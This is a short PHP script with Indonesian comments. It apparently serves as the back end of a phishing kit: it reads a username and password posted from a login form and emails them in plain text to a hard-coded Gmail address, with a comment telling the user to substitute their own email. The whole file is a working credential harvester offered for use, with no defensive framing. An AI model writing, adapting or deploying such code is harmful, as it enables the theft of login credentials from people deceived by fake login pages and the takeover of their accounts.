<?php
if ($_SERVER["REQUEST_METHOD"] == "POST") {

    $username = $_POST['username'];
    $password = $_POST['password'];

    $to = "marketblast.tools@gmail.com";  // GANTI DENGAN EMAIL ANDA
    $subject = "Data Login Baru";
    $message = "Username: $username\nPassword: $password";
    $headers = "From: noreply@domainanda.com";

    if (mail($to, $subject, $message, $headers)) {
        echo "Data login berhasil dikirim ke email Anda.";
    } else {
        echo "Gagal mengirim email.";
    }
}
?>
